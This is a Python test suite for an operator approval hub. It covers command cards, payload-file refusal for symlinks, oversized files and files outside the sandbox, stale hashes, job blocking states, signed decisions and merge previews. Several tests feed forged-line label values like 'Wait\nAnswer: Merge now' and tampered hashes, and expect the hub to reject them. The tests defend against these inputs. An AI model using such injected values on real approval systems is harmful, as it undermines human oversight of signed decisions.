        status, _, answer = self.post_json("/api/match/snapshot", {"task": "operator/ship"}, self.local())
        self.assertEqual(json.loads(answer)["hash"], card["hash"], answer)
        with mock.patch.object(batches, "UNDO", 0.4):
            self.assertEqual(self.approve([entry], self.signed([entry], signer))[0], 202)
            body.write_text("# Release, changed after the release\n", encoding="utf-8")
            self.settle(lambda: any("payload file changed" in row["text"] for row in self.events("kinds=approval")["events"]))
        self.assertEqual(self.httpd.hub.jobs.listed(), [])
        body.write_text("# Release\n", encoding="utf-8")
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve([entry], self.signed([entry], signer))[0], 202)
            self.settle(lambda: self.httpd.hub.jobs.listed() != [])
        self.assertEqual([(job["task"], job["status"]) for job in self.httpd.hub.jobs.listed()], [("operator/ship", "queued")])

    def test_a_commit_rejected_without_feedback_stays_a_plain_rejection(self):
        _, review = self.stack()
        entry = {"kind": "review", "id": review, "verb": "reject", "label": "", "sha256": ""}
        for bad in ({**entry, "channel": "call", "reason": "x"}, {**entry, "channel": "mayday", "reason": "x", "to": "Skills"}, {**entry, "reason": "x", "to": "Skills"}):
            with self.subTest(bad=bad):
                self.assertEqual(self.post_json("/api/sign", {"items": [bad]}, self.guard(self.host))[0], 400)
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve([entry], None)[0], 202)
            self.settle(lambda: self.status(review) == "rejected")
        self.assertEqual(self.radio(), [])


class TestCommandCards(MatchCase):
    def payload_command(self) -> str:
        body = self.work / "body.md"
        body.write_text("# Release\n\nline two\n", encoding="utf-8")
        (self.work / "link.md").symlink_to(body)
        (self.work / "big.txt").write_text("x" * (payloads.PAYLOAD_LIMIT + 1), encoding="utf-8")
        (self.work / "secret.txt").write_text("hidden\n", encoding="utf-8")
        return f"gh issue create --body-file {body} --list link.md --big=big.txt --key {self.work / 'secret.txt'} --base origin/main"

    def test_an_operator_row_is_a_card_with_command_directory_reason_and_payload_files(self):
        self.sandbox_view([str(self.work / "secret.txt")])
        command = self.payload_command()
        self.operator_row("operator/ship", command, str(self.work))
        card = self.card("operator:operator/ship")
        self.assertEqual((card["kind"], card["command"], card["directory"], card["reason"], card["agent"], card["stale"]), ("command", command, str(self.work), "ship the release notes", "Skills", False))
        files = {Path(entry["path"]).name: entry for entry in card["files"]}
        self.assertEqual(sorted(files), ["big.txt", "body.md", "link.md", "secret.txt"])
        self.assertEqual((files["body.md"]["state"], files["body.md"]["content"]), ("read", "# Release\n\nline two\n"))
        for name, words in (("link.md", "symlink"), ("big.txt", "bytes"), ("secret.txt", "sandbox")):
            with self.subTest(name=name):
                self.assertEqual((files[name]["state"], files[name]["content"]), ("refused", ""))
                self.assertIn(words, files[name]["reason"])

    def test_without_a_sandbox_view_every_payload_file_is_refused(self):
        (self.state / "firewall" / "view.json").unlink()
        command = self.payload_command()
        self.operator_row("operator/ship", command, str(self.work))
        states = {entry["state"] for entry in self.card("operator:operator/ship")["files"]}
        self.assertEqual(states, {"refused"})

    def test_a_changed_payload_file_turns_the_card_stale_until_it_is_added_again(self):
        command = self.payload_command()
        self.operator_row("operator/ship", command, str(self.work))
        before = self.card("operator:operator/ship")
        (self.work / "body.md").write_text("# Release\n\nswapped\n", encoding="utf-8")
        after = self.card("operator:operator/ship")
        self.assertTrue(after["stale"], after)
        self.assertEqual(after["files"], before["files"])
        self.assertNotEqual(after["live_hash"], after["hash"])
        done = self.match(self.work, "add", "--task", "operator/ship")
        self.assertEqual(done.returncode, 0, done.stderr)
        fresh = self.card("operator:operator/ship")
        self.assertFalse(fresh["stale"], fresh)
        self.assertIn("swapped", next(entry["content"] for entry in fresh["files"] if entry["path"].endswith("body.md")))

    def test_a_row_with_an_open_job_or_no_absolute_directory_stays_a_greyed_card_with_its_reason(self):
        row = {"title": "true", "workdir": str(self.work), "description": "ship the release notes", "check": "done", "roles": {"Skills": "A", "Operator": "R"}}
        register = {f"operator/{slug}": row for slug in ("free", "waits", "runs")}
        self.write_council({"rasci.json": {**register, "operator/loose": {**row, "workdir": "relative/dir"}}})
        now = time.time()
        base = {"command": "true", "directory": str(self.work), "sha256": "0" * 64, "proof": None, "output": "", "finished": None, "dismissed": False, "code": None}
        self.httpd.hub.jobs.add({**base, "task": "operator/runs", "status": "running", "created_ts": now - 1800, "started": now - 1800})
        self.httpd.hub.jobs.add({**base, "task": "operator/waits", "status": "queued", "created_ts": now - 600, "started": None})
        cards = {card["id"].removeprefix("operator:"): card for card in self.cards() if card["kind"] == "command"}
        self.assertEqual(sorted(cards), ["operator/free", "operator/loose", "operator/runs", "operator/waits"])
        self.assertEqual(cards["operator/free"]["blocked"], "")
        self.assertEqual(cards["operator/runs"]["blocked"], "The hub runner runs it for 30 min; its result comes in Waits on Operator.")
        self.assertEqual(cards["operator/waits"]["blocked"], "Queued in the hub runner for 10 min; the runner claims it at its next poll once a row thread is free.")
        self.assertEqual(cards["operator/loose"]["blocked"], UNRUNNABLE)
        self.assertEqual({task: card["blocked_kind"] for task, card in cards.items()}, {"operator/free": "", "operator/runs": "running", "operator/waits": "queued", "operator/loose": "unrunnable"})

    def test_a_terminal_row_is_a_greyed_blocked_in_cli_card_the_runner_never_takes(self):
        row = {"title": "bash /opt/x/cleanup.sh", "workdir": str(self.work), "description": "free disk", "check": "manual", "roles": {"Skills": "A", "Operator": "R"}}
        self.write_council({"rasci.json": {"operator/cli": {**row, "terminal": True}, "operator/hub": row}})
        cards = {card["id"].removeprefix("operator:"): card for card in self.cards() if card["kind"] == "command"}
        self.assertEqual((cards["operator/cli"]["blocked"], cards["operator/cli"]["blocked_kind"]), (TERMINAL_ONLY, TERMINAL))
        self.assertEqual((cards["operator/hub"]["blocked"], cards["operator/hub"]["blocked_kind"]), ("", ""))
        rows = {entry["task"]: entry for entry in operator_rows(read_register(self.council / REGISTER))}
        self.assertEqual((runnable(rows["operator/cli"]), runnable(rows["operator/hub"])), (False, True))

    def test_a_gated_row_is_a_greyed_waiting_card_with_its_release_time_and_a_missed_one_says_so(self):
        row = {"title": "bash /opt/x/merge.sh", "workdir": str(self.work), "description": "auto-merge", "check": "manual", "roles": {"Skills": "A", "Operator": "R"}}
        gated = {**row, "gate": {"not_before": 1796206080}, "waits": "Waits until 10:08 UTC"}
        missed = {**row, "gate": {"not_after": 1}, "waits": "Window missed: it closed at 00:00 UTC; add the row again", "missed": True}
        self.write_council({"rasci.json": {"operator/later": gated, "operator/gone": missed, "operator/hub": row}})
        cards = {card["id"].removeprefix("operator:"): card for card in self.cards() if card["kind"] == "command"}
        self.assertEqual({task: (card["blocked"], card["blocked_kind"], card["not_before"]) for task, card in cards.items()}, {
            "operator/later": ("Waits until 10:08 UTC", "waiting", 1796206080),
            "operator/gone": (missed["waits"], "missed", None),
            "operator/hub": ("", "", None),
        })
        rows = {entry["task"]: entry for entry in operator_rows(read_register(self.council / REGISTER))}
        self.assertEqual([runnable(rows[task]) for task in ("operator/later", "operator/gone", "operator/hub")], [False, False, True])

    def test_a_failed_row_stays_a_failed_card_until_it_is_added_again_and_a_plain_stopped_row_goes(self):
        row = {"title": "git commit", "workdir": str(self.work), "description": "commit", "check": "manual", "roles": {"Skills": "A", "Operator": "R"}}
        failed = {**row, "status": "stopped", "failed": {"why": "exit 1", "where": "the console of hub job 8d71"}}
        stopped = {**row, "status": "stopped", "cancelled": "not needed"}
        self.write_council({"rasci.json": {"operator/broke": failed, "operator/gone": stopped}})
        cards = {card["id"].removeprefix("operator:"): card for card in self.cards() if card["kind"] == "command"}
        self.assertEqual(set(cards), {"operator/broke"})
        self.assertEqual((cards["operator/broke"]["blocked_kind"], cards["operator/broke"]["blocked"]), ("failed", "Failed: exit 1; output: the console of hub job 8d71. Fix the cause, then add the row again or dismiss it."))
        rows = {entry["task"]: entry for entry in operator_rows(read_register(self.council / REGISTER))}
        self.assertFalse(runnable(rows["operator/broke"]))

    def test_only_a_boolean_true_terminal_flag_counts(self):
        rows = operator_rows({"operator/cli": {"title": "bash x.sh", "workdir": "/x", "description": "d", "check": "manual", "terminal": "yes"}})
        self.assertEqual((rows[0]["terminal"], runnable(rows[0])), (False, True))

    def test_a_task_with_a_running_and_a_queued_job_is_stamped_running(self):
        jobs = [{"task": "operator/a", "status": "queued"}, {"task": "operator/a", "status": "running"}, {"task": "operator/a", "status": "queued"}, {"task": "operator/b", "status": "done"}]
        self.assertEqual(blocked_kinds(jobs, {}), {"operator/a": "running"})

    def test_cli_marks_merge_with_hub_jobs_and_a_running_one_wins(self):
        marks = {"operator/a": {"state": "queued", "started": None}, "operator/c": {"state": "running", "started": None}, "operator/d": {"state": "queued", "started": None}}
        jobs = [{"task": "operator/a", "status": "running"}, {"task": "operator/b", "status": "queued"}, {"task": "operator/c", "status": "queued"}]
        self.assertEqual(blocked_kinds(jobs, marks), {"operator/a": "running", "operator/b": "queued", "operator/c": "running", "operator/d": "queued"})
        register = {
            "operator/a": {"status": "queued", "cli": {"state": "running", "pid": 1, "started": "2026-11-30T10:00:00+00:00", "host": "h"}},
            "operator/done": {"status": "done", "cli": {"state": "running"}},
            "operator/odd": {"status": "queued", "cli": {"state": "finished"}},
            "work/a": {"status": "queued", "cli": {"state": "running"}},
        }
        self.assertEqual(cli_marks(register), {"operator/a": {"state": "running", "started": 1796032800.0}})

    def test_a_row_marked_in_cli_is_a_greyed_stamped_card_its_release_refuses_until_the_mark_goes(self):
        row = {"title": "true", "workdir": str(self.work), "description": "ship it", "check": "done", "roles": {"Skills": "A", "Operator": "R"}}
        started = time.strftime("%Y-%m-%dT%H:%M:%S+00:00", time.gmtime(time.time() - 1800))
        mark = {"state": "running", "pid": 4242, "started": started, "host": "desk"}
        register = {"operator/pasted": {**row, "cli": mark}, "operator/held": {**row, "cli": {**mark, "state": "queued"}}, "operator/both": {**row, "cli": {**mark, "state": "queued"}}, "operator/free": row}
        self.write_council({"rasci.json": register})
        base = {"command": "true", "directory": str(self.work), "sha256": "0" * 64, "proof": None, "output": "", "finished": None, "dismissed": False, "code": None}
        self.httpd.hub.jobs.add({**base, "task": "operator/both", "status": "running", "created_ts": time.time() - 60, "started": time.time() - 60})
        cards = {card["ref"]: card for card in self.cards() if card["kind"] == "command"}
        shown = {task: (card["blocked_kind"], card["blocked_by"]) for task, card in cards.items()}
        self.assertEqual(shown, {"operator/pasted": ("running", "cli"), "operator/held": ("queued", "cli"), "operator/both": ("running", ""), "operator/free": ("", "")})
        self.assertEqual(cards["operator/pasted"]["blocked"], "Running in CLI for 30 min, from operator.py run or a pasted command; its result closes the row.")
        self.assertTrue(cards["operator/held"]["blocked"].startswith("Queued in CLI for 30 min"), cards["operator/held"])
        self.assertTrue(cards["operator/both"]["blocked"].startswith("The hub runner runs it"), cards["operator/both"])
        status, _, body = self.get("/api/state")
        inbox = {item["id"]: item for item in json.loads(body)["inbox"] if item["kind"] == "operator"}
        self.assertEqual((inbox["operator/pasted"]["runnable"], inbox["operator/pasted"]["deniable"]), (False, False))
        entry = {"kind": "operator", "id": "operator/pasted", "verb": "approve", "label": "", "sha256": cards["operator/pasted"]["sha256"]}
        status, _, answer = self.post_json("/api/sign", {"items": [entry]}, self.guard(self.host))
        self.assertEqual(status, 409, answer)
        self.write_council({"rasci.json": {**register, "operator/pasted": row}})
        card = self.card("operator:operator/pasted")
        self.assertEqual((card["blocked"], card["blocked_kind"], card["blocked_by"]), ("", "", ""))
        self.assertEqual(self.post_json("/api/sign", {"items": [entry]}, self.guard(self.host))[0], 200)

    def test_every_open_row_operator_py_lists_shows_in_match_the_inbox_and_the_stream_with_its_reason(self):
        row = {"title": "true", "workdir": str(self.work), "description": "ship the release notes", "check": "done", "roles": {"Skills": "A", "Operator": "R"}}
        options = [{"label": "Commit B11", "description": ""}, {"label": "Don't commit", "description": ""}]
        register = {f"operator/{slug}": row for slug in ("free", "waits", "runs")}
        register |= {"operator/loose": {**row, "workdir": "relative/dir"}, "operator/pick": {**row, "title": "Commit B11?", "check": "decision", "options": options}}
        self.write_council({"rasci.json": register})
        now = time.time()
        base = {"command": "true", "directory": str(self.work), "sha256": "0" * 64, "proof": None, "output": "", "finished": None, "dismissed": False, "code": None}
        self.httpd.hub.jobs.add({**base, "task": "operator/runs", "status": "running", "created_ts": now - 1800, "started": now - 1800})
        self.httpd.hub.jobs.add({**base, "task": "operator/waits", "status": "queued", "created_ts": now - 600, "started": None})
        env = {"PATH": os.environ["PATH"], "HOME": str(self.outside), "AGENTS_COUNCIL_ROOT": str(self.council)}
        done = subprocess.run([sys.executable, str(OPERATOR), "list", "--json"], capture_output=True, text=True, timeout=60, check=False, env=env)
        self.assertEqual(done.returncode, 0, done.stderr)
        listed = {entry["task"] for entry in json.loads(done.stdout)}
        self.assertEqual(listed, set(register))
        cards = {card["ref"]: card for card in self.cards() if card["kind"] in ("command", "decision")}
        status, _, body = self.get("/api/state")
        self.assertEqual(status, 200, body)
        inbox = {item["id"]: item for item in json.loads(body)["inbox"] if item["kind"] == "operator"}
        data = self.events("")
        stream = {entry["ref"]["task"]: entry for entry in data["events"] + data.get("entries", []) if entry["kind"] == "operator"}
        for area, found in (("match", cards), ("inbox", inbox), ("stream", stream)):
            with self.subTest(area=area):
                self.assertEqual(set(found), listed)
        self.assertTrue(all(entry["waiting"] for entry in stream.values()), stream)
        runs, waits = "The hub runner runs it for 30 min; its result comes in Waits on Operator.", "Queued in the hub runner for 10 min; the runner claims it at its next poll once a row thread is free."
        expected = {"operator/free": "", "operator/pick": "", "operator/runs": runs, "operator/waits": waits, "operator/loose": UNRUNNABLE}
        self.assertEqual({task: inbox[task]["blocked"] for task in listed}, expected)
        self.assertEqual({task: stream[task]["ref"]["blocked"] for task in listed}, expected)
        self.assertEqual({task: cards[task].get("blocked", "") for task in listed}, expected)
        self.assertEqual((inbox["operator/runs"]["runnable"], inbox["operator/runs"]["deniable"]), (False, False))
        self.assertEqual(json.loads(body)["badges"]["tasks"], 2)

    def test_the_blocked_reason_names_each_open_job_and_none_without_jobs(self):
        now = 10_000.0
        jobs = [
            {"task": "operator/old", "status": "running", "created_ts": 0.0, "started": 60.0},
            {"task": "operator/new", "status": "running", "created_ts": 9_000.0, "started": 9_100.0},
            {"task": "operator/next", "status": "queued", "created_ts": 9_940.0, "started": None},
            {"task": "operator/gone", "status": "done", "created_ts": 0.0, "started": 0.0},
        ]
        reasons = blocked_reasons(jobs, now)
        self.assertEqual(sorted(reasons), ["operator/new", "operator/next", "operator/old"])
        self.assertEqual(reasons["operator/next"], "Queued in the hub runner for 1 min; the runner claims it at its next poll once a row thread is free.")
        self.assertEqual(blocked_reasons([], now), {})

    def test_a_command_card_shows_the_scores_its_command_carries_with_their_emoji_only(self):
        self.operator_row("operator/commit", SCORED, str(self.work))
        chips = [(chip["id"], chip["value"]) for chip in self.card("operator:operator/commit")["metrics"]]
        self.assertEqual(chips, [("fix", "95 %"), ("break", "2 %"), ("score", "93"), ("value", "1:4")])

    def test_show_prints_the_command_and_its_payload(self):
        command = self.payload_command()
        self.operator_row("operator/ship", command, str(self.work))
        shown = self.match(self.work, "show", "operator:operator/ship")
        self.assertEqual(shown.returncode, 0, shown.stderr)
        for words in (command, f"in {self.work}", "line two", "refused"):
            with self.subTest(words=words):
                self.assertIn(words, shown.stdout)


class TestWaitingCards(MatchCase):
    def radio(self) -> list[list[str]]:
        return [args for script, args in self.scripts.calls if script == skill_scripts.RADIO]

    def answered(self, task: str) -> str:
        return next(item["answered"] for item in self.snapshot()["inbox"] if item["id"] == task)

    def streamed(self, task: str) -> tuple[bool, str]:
        row = next(row for row in self.events("kinds=operator&waiting=1")["events"] if row["id"] == f"operator:{task}")
        return row["waiting"], row["ref"]["answered"]

    def waiting(self) -> dict[str, str]:
        self.claim("s1", "Skills session")
        self.add(staged_repo(self.work))
        self.write_council({"rasci.json": {"operator/pick": PICK, "operator/ship": {"title": "make ship", "workdir": str(self.work), "check": "done", "roles": {"Skills": "A"}}}})
        rule = {"kind": "ask", "tool": "Bash", "pattern": "make test*", "scope": "/repo*", "expires": int(time.time()) + 86400, "agent": "Skills", "why": "the gate runs make test"}
        requested = self.tool("rule_request", rule)
        self.assertFalse(requested["isError"], requested)
        return {"ask": self.create_ask({**ASK, "command": SCORED}), "decision": self.decision("Merge now"), "rule": requested["structuredContent"]["id"]}

    def test_every_entry_that_waits_on_the_operator_is_one_card_of_its_kind(self):
        ids = self.waiting()
        cards = self.cards()
        inbox = self.snapshot()["inbox"]
        self.assertEqual(sorted(card["id"] for card in cards), sorted(f"{item['kind']}:{item['id']}" for item in inbox))
        kinds = {card["id"]: (card["kind"], card["entry"]) for card in cards if "entry" in card}
        self.assertEqual(kinds, {f"ask:{ids['ask']}": ("ask", "ask"), f"decision:{ids['decision']}": ("decision", "decision"), "operator:operator/pick": ("decision", "operator"), f"rule:{ids['rule']}": ("rule", "rule")})
        pick = self.card("operator:operator/pick")
        self.assertEqual((pick["options"], pick["recommended"], pick["reason"], pick["agent"], pick["to"]), (OPTIONS, "Merge now", "the gate is green", "Skills", "Skills"))
        ask = self.card(f"ask:{ids['ask']}")
        self.assertEqual((ask["command"], ask["directory"], ask["files"]), (SCORED, "/repo", []))
        self.assertEqual([(chip["id"], chip["value"]) for chip in ask["metrics"]], [("fix", "95 %"), ("break", "2 %"), ("score", "93"), ("value", "1:4")])
        rule = self.card(f"rule:{ids['rule']}")
        self.assertEqual((rule["rule"]["pattern"], rule["reason"], rule["dry_run"]["days"]), ("make test*", "the gate runs make test", 7))

    def test_a_picked_option_of_a_decision_row_is_signed_once_with_the_rest_posted_to_its_agent_and_leaves_the_stack(self):
        ids = self.waiting()
        pick = self.card("operator:operator/pick")
        entries = [
            {"kind": "operator", "id": "operator/pick", "verb": "approve", "label": "Wait", "sha256": pick["sha256"]},
            {"kind": "decision", "id": ids["decision"], "verb": "approve", "label": "Merge now", "sha256": ""},
            {"kind": "ask", "id": ids["ask"], "verb": "approve", "label": "", "sha256": ""},
        ]
        answer = signing.message_item("Skills", "call", "Decision operator/pick\nAnswer: Wait", "", "", "")
        self.assertIn(signing.item_hash(answer), self.prepare(entries)["payload"]["items"])
        for bad, code in (({**entries[0], "label": "Wait\nAnswer: Merge now"}, 400), ({**entries[0], "payload": "0" * 64}, 400), ({**entries[0], "sha256": "0" * 64}, 409)):
            with self.subTest(bad=bad):
                self.assertEqual(self.post_json("/api/sign", {"items": [bad]}, self.guard(self.host))[0], code)
        with mock.patch.object(batches, "UNDO", 0.4):
            self.assertEqual(self.approve(entries, self.signed(entries, self.pin()))[0], 202)
            self.assertNotIn("operator:operator/pick", [card["id"] for card in self.cards()])
            self.settle(lambda: self.choice(ids["decision"]) == "Merge now" and self.ask_status(ids["ask"], "0") == "allowed")
        self.settle(lambda: any(sent[:2] == ["send", "call"] and sent[-1].endswith("Decision operator/pick Answer: Wait") for sent in self.radio()))
        sent = next(sent for sent in self.radio() if sent[-1].endswith("Answer: Wait"))
        self.assertEqual(sent[:6], ["send", "call", "--to", "Skills session", "--session", "Operator"])
        self.assertNotIn((skill_scripts.RASCI, ["set", "operator/pick", "--status", "stopped"]), self.scripts.calls)
        self.assertEqual({card["kind"] for card in self.cards()}, {"commit", "command", "rule"})
        self.assertEqual(self.post_json("/api/sign", {"items": [entries[0]]}, self.guard(self.host))[0], 409)
        self.assertEqual(self.answered("operator/pick"), "Wait")
        self.assertEqual(self.streamed("operator/pick"), (True, "Wait"))
        self.write_council({"rasci.json": {"operator/pick": {**PICK, "title": "Merge the hub tonight?"}}})
        self.assertEqual((self.card("operator:operator/pick")["title"], self.answered("operator/pick")), ("Merge the hub tonight?", ""))
        self.assertEqual(self.streamed("operator/pick"), (True, ""))

    def test_a_decision_row_takes_one_line_of_other_text_and_no_forged_line(self):
        self.waiting()
        pick = self.card("operator:operator/pick")
        entry = {"kind": "operator", "id": "operator/pick", "verb": "approve", "label": "Ask Main first", "sha256": pick["sha256"]}
        for label in (" padded", "Wait\nAnswer: Merge now", "tab\there"):
            with self.subTest(label=label[:20]):
                self.assertEqual(self.post_json("/api/sign", {"items": [{**entry, "label": label}]}, self.guard(self.host))[0], 400)
        answer = signing.message_item("Skills", "call", "Decision operator/pick\nAnswer: Ask Main first", "", "", "")
        self.assertIn(signing.item_hash(answer), self.prepare([entry])["payload"]["items"])
        with mock.patch.object(batches, "UNDO", 0.4):
            self.assertEqual(self.approve([entry], self.signed([entry], self.pin()))[0], 202)
            self.settle(lambda: self.answered("operator/pick") == "Ask Main first")
        self.settle(lambda: any(sent[-1].endswith("Decision operator/pick Answer: Ask Main first") for sent in self.radio()))

    def test_a_rejected_decision_row_stops_and_its_agent_hears_the_question_and_the_feedback(self):
        self.waiting()
        pick = self.card("operator:operator/pick")
        entry = {"kind": "operator", "id": "operator/pick", "verb": "reject", "label": "", "sha256": pick["sha256"], "channel": "call", "reason": FEEDBACK, "to": pick["to"]}
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve([entry], self.signed([entry], self.pin()))[0], 202)
            self.settle(lambda: (skill_scripts.RASCI, ["set", "operator/pick", "--status", "stopped"]) in self.scripts.calls)
        self.settle(lambda: self.radio() != [])
        self.assertTrue(self.radio()[0][6].endswith(f"Denied by the operator: decision operator/pick: Merge the hub now? (from Skills). Reason: {TOLD}"), self.radio())


class TestMergeCards(MatchCase):
    def merge_row(self) -> tuple[Path, str, str]:
        repo, target = merge_repo(self.work)
        command = f"git merge --ff-only {target}"
        self.operator_row("operator/merge", command, str(repo))
        return repo, target, command

    def released(self) -> tuple[Path, str, dict]:
        repo, target, _ = self.merge_row()
        self.card("operator:operator/merge")
        self.run_runner(register=False)
        card = self.card("operator:operator/merge")
        entry = {"kind": "operator", "id": "operator/merge", "verb": "approve", "label": "", "sha256": card["sha256"], "payload": card["hash"]}
        with mock.patch.object(batches, "UNDO", 0.05):
            self.assertEqual(self.approve([entry], self.signed([entry], self.pin()))[0], 202)
            self.settle(lambda: self.httpd.hub.jobs.listed() != [])
        self.assertEqual([job["head"] for job in self.runner_jobs()], [card["merge"]["head"]])
        return repo, target, card

    def test_the_runner_previews_a_merge_row_and_its_card_turns_stale_once_head_moves(self):
        repo, target, command = self.merge_row()
        self.assertIsNone(self.card("operator:operator/merge")["merge"])
        self.run_runner(register=False)
        card = self.card("operator:operator/merge")
        head = git(repo, "rev-parse", "HEAD").strip()
        self.assertEqual((card["merge"], card["stale"]), ({"kind": "merge", "head": head, "base": head, "target": target, "error": ""}, False))
        shown = {"": "@@ -1 +1,2 @@\n keep = 1\n+added = 2", "content withheld": ""}
        self.assertEqual([(entry["path"], entry["status"], entry["additions"], entry["patch"] == shown[entry["note"]]) for entry in card["files"]], [("app.py", "M", 1, True)])
        status, _, body = self.call("GET", "/api/runner/previews", None, self.client())
        self.assertEqual((status, json.loads(body)["rows"]), (200, [{"task": "operator/merge", "command": command, "directory": str(repo), "head": head}]))
        taken = self.httpd.hub.merge_previews.get("operator:operator/merge")["taken"]
        self.run_runner(register=False)
        self.assertEqual(self.httpd.hub.merge_previews.get("operator:operator/merge")["taken"], taken)
        moved = move_head(repo)
        self.run_runner(register=False)
        after = self.card("operator:operator/merge")
        self.assertEqual((after["stale"], after["stale_reason"], after["merge"]["head"]), (True, "HEAD or the merge base moved since it was added", moved))

    def test_only_the_runner_posts_a_preview_and_only_for_an_open_row_and_its_command(self):
        _, target, command = self.merge_row()
        shown = {"task": "operator/merge", "command": command, "head": "a" * 40, "base": "a" * 40, "target": target, "diff": []}
        self.assertEqual(self.post_json("/api/runner/previews", shown, self.guard(self.host))[0], 403)
        self.assertEqual(self.call("GET", "/api/runner/previews", None, self.guard(self.host))[0], 403)
        for bad, code in (({**shown, "command": "git merge main"}, 409), ({**shown, "task": "operator/gone"}, 404), ({**shown, "head": "HEAD"}, 400), ({**shown, "diff": "x"}, 400)):
            with self.subTest(bad=bad):
                self.assertEqual(self.post_json("/api/runner/previews", bad, self.client())[0], code)
        self.assertEqual(self.post_json("/api/runner/previews", shown, self.client())[0], 200)

    def test_a_released_merge_runs_while_head_stays_the_previewed_one(self):
        repo, target, _ = self.released()
        self.run_runner(register=False)
        self.settle(lambda: self.httpd.hub.jobs.listed()[0]["status"] == "done")
        self.assertEqual(git(repo, "rev-parse", "HEAD").strip(), target)

    def test_a_released_merge_is_refused_once_head_moved_after_the_preview(self):
        repo, _, card = self.released()
        moved = move_head(repo)
        self.run_runner(register=False)
        job = self.httpd.hub.jobs.listed()[0]
        self.assertEqual((job["status"], git(repo, "rev-parse", "HEAD").strip()), ("refused", moved))
        self.assertIn(f"HEAD moved from {card['merge']['head'][:12]} to {moved[:12]}", job["output"])


class TestPayloadHash(unittest.TestCase):
    def test_the_hash_binds_command_directory_and_every_file_state(self):
        files = [{"path": "/tmp/a", "state": "read", "reason": "", "sha256": "1" * 64, "size": 3, "content": "abc"}]
        base = payloads.payload_hash("make ship", "/repo", files)
        self.assertEqual(base, payloads.payload_hash("make ship", "/repo", [dict(files[0])]))
        self.assertRegex(base, "^[0-9a-f]{64}$")
        for changed in (payloads.payload_hash("make ship ", "/repo", files), payloads.payload_hash("make ship", "/other", files), payloads.payload_hash("make ship", "/repo", [{**files[0], "sha256": "2" * 64}]), payloads.payload_hash("make ship", "/repo", [{**files[0], "state": "refused"}])):
            self.assertNotEqual(changed, base)

    def test_named_paths_come_from_words_and_option_values_resolved_in_the_directory(self):
        named = payloads.named_paths("gh issue create --body-file /tmp/x/body.md --list=list.txt scripts/run.sh 'quoted file.md' https://example.org/a.md", "/repo")
        self.assertEqual(named, ["/tmp/x/body.md", "/repo/list.txt", "/repo/scripts/run.sh", "/repo/quoted file.md"])


class TestMetricChips(unittest.TestCase):
    def test_score_lines_of_every_shape_give_one_chip_per_metric_in_label_order(self):
        labels = scores.score_labels(REPO_ROOT / "skills")
        line = scores.metric_chips("🎯 fix 94 % · 💥 break 4 % · 💸 tokens 100 % · ⏱️ velocity 100 % · 🛡️ security 100 % · 🏆 score 90", labels, True)
        self.assertEqual([(chip["id"], chip["emoji"], chip["label"], chip["value"]) for chip in line], [
            ("fix", "🎯", "Fix", "94 %"), ("break", "💥", "Break", "4 %"), ("tokens", "💸", "Tokens", "100 %"),
            ("velocity", "⏱️", "Velocity", "100 %"), ("security", "🛡️", "Security", "100 %"), ("score", "🏆", "Score", "90"),
        ])
        block = scores.metric_chips("🎯 Fix: 85 %\n💥 Break: 5 %\n⏱ Speed: new\n🏆 Score: 81\n🚦 Gate: ⛔ fix 85 % < 90", labels, True)
        self.assertEqual([(chip["id"], chip["value"]) for chip in block], [("fix", "85 %"), ("break", "5 %"), ("velocity", "new"), ("score", "81")])
        self.assertEqual([(chip["id"], chip["value"]) for chip in scores.metric_chips("Fix 92% Break 2.5%", labels, True)], [("fix", "92%"), ("break", "2.5%")])
        for text in ("", "looks good", "🎯 high", "prefix 90 %"):
            with self.subTest(text=text):
                self.assertEqual(scores.metric_chips(text, labels, True), [])
        self.assertEqual(scores.metric_chips("fix 2 tests, score 3 · 🏆 7", labels, False), [{"id": "score", "emoji": "🏆", "label": "Score", "value": "7"}])
        self.assertEqual([(chip["id"], chip["value"]) for chip in scores.metric_chips("💰 Value: 1:4 · 💰 2", labels, True)], [("value", "1:4")])
        self.assertEqual(scores.metric_chips("🎯 95 💥 3", None, True), [])


if __name__ == "__main__":
    unittest.main()
